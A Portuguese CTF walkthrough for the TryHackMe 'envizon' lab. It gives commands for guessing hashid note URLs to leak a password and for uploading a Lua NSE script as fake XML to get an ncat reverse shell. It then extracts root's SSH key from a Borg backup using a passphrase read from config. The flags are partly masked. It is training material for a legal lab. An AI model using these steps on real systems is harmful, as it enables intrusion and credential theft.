# envizon

Sala: [envizon](https://tryhackme.com/room/envizon) · Challenge · Hard

Inicie a Lab Machine e use a Kali local na VPN. Substitua `<IP>` pelo endereço do alvo e `<VPN_IP>` pelo IP da Kali. A sala informa o código-fonte da versão de laboratório em [envizon_thm](https://gitlab.com/evait-security/envizon_thm); a análise dos controladores, modelos e fluxo de scans ajuda a localizar cada etapa.

## 1. Nota pública e senha da aplicação

```bash
export IP=<IP>
nmap -Pn -sV -p22,3000 "$IP"
curl -ks "https://$IP:3000/notes/1" | head -n 40
```

O índice de notas pede login, mas a nota 1 pode ser aberta diretamente. Seu texto aponta para outra nota, de ID numérico `380`, que contém a senha da instância. A aplicação usa o modelo `Note` com a gem `acts_as_hashids` e comprimento mínimo de 30 caracteres. Como não foi definido outro segredo, o nome do modelo é usado como *salt*.

Na Kali, instale `hashids` em um ambiente isolado e calcule a rota da nota 380. O primeiro `assert` confere o cálculo contra o ID da nota 1 visível no link de edição dela:

```bash
python3 -m venv /tmp/envizon-hashids
/tmp/envizon-hashids/bin/pip install hashids
/tmp/envizon-hashids/bin/python - <<'PY'
from hashids import Hashids

h = Hashids(salt='Note', min_length=30)
assert h.encode(1) == 'Q36xB7PpDGnZ0ED4E28qrdRgkzyJbw'
print(h.encode(380))
PY
```

Abra `https://<IP>:3000/notes/<HASHID_DA_NOTA_380>` e leia a senha. Use-a na página inicial do envizon e responda à primeira pergunta.

## 2. Upload de script NSE e flag local

Na aplicação autenticada, inspecione a opção de importar scans Nmap em XML. O upload aceita o conteúdo mesmo quando não é XML válido; a tarefa de importação falha, mas deixa o arquivo salvo no servidor. O formulário de scan manual também permite incluir opções do Nmap, inclusive `--script`. Esses dois caminhos se encontram na execução de um script NSE enviado pelo usuário.

Na pasta `categorias/exploracao-web-e-sistemas` deste repositório, gere um arquivo para o laboratório com o [auxiliar](scripts/envizon_nse.py). Ele escreve código Lua NSE no arquivo `.xml` que será importado:

```bash
python3 scripts/envizon_nse.py <VPN_IP> --port 4444 --output envizon_scan.xml
```

Importe `envizon_scan.xml` na aplicação. Em **Tasks**, abra o erro da importação e anote o caminho completo do arquivo que ela salvou. Ele costuma ficar sob `/usr/src/app/envizon/nmap/uploads/`, mas use o caminho mostrado pela sua própria tarefa.

Na Kali, mantenha uma porta de teste aberta e, em outro terminal, espere a shell reversa:

```bash
python3 -m http.server 5000
nc -lvnp 4444
```

Na área **Scans → Manual scan** do envizon, informe como destino o IP da Kali. No campo de opções do Nmap, use o caminho que a tarefa mostrou:

```text
-Pn -p 5000 --script /usr/src/app/envizon/nmap/uploads/<ARQUIVO_SALVO>
```

A função `action` do script NSE chama `ncat` para retornar uma shell. Confira `id` na conexão recebida; esse root é do contêiner da aplicação. Leia a flag local:

```bash
id
cat /root/local.txt
```

## 3. Backup Borg e flag do host

Dentro do contêiner, a presença de `/.dockerenv` diferencia o root atual do root da máquina hospedeira. A pasta `/var/backup` é um repositório Borg. A configuração do `borgmatic` informa o caminho e a senha desse repositório:

```bash
ls -la /.dockerenv /var/backup
cat /var/backup/README
grep -Ei 'passphrase|repository|encryption' /etc/borgmatic/config.yaml
export BORG_PASSPHRASE='<SENHA_LIDA_NO_CONFIG>'
borg list /var/backup
```

Forneça ao Borg a senha lida do arquivo, sem registrá-la no guia. Escolha uma das cópias listadas e extraia o material em uma pasta temporária do contêiner:

```bash
mkdir -p /tmp/envizon-restore
cd /tmp/envizon-restore
borg extract /var/backup::<NOME_DO_BACKUP> root/.ssh/id_ed25519
ls -l root/.ssh/id_ed25519
```

Transfira a chave do backup para a Kali pela shell do laboratório (por exemplo, exibindo o arquivo em Base64 e decodificando-o localmente). Restrinja as permissões antes do SSH:

```bash
chmod 600 id_envizon
ssh -i id_envizon root@"$IP"
id
cat /root/root.txt
```

Apague a cópia local da chave ao terminar, limpe os arquivos temporários da VM e encerre a Lab Machine.

## Perguntas e respostas mascaradas

| Tarefa | # | Pergunta | Resposta mascarada |
| --- | --- | --- | --- |
| - | 1 | What password is used by the current envizon instance? | `rE8...` |
| - | 2 | local.txt | `795...` |
| - | 3 | root.txt | `409...` |

## Arquivos auxiliares

- [envizon_nse.py](scripts/envizon_nse.py) — gera o script NSE Lua como um arquivo `.xml` para o upload de scans da sala.
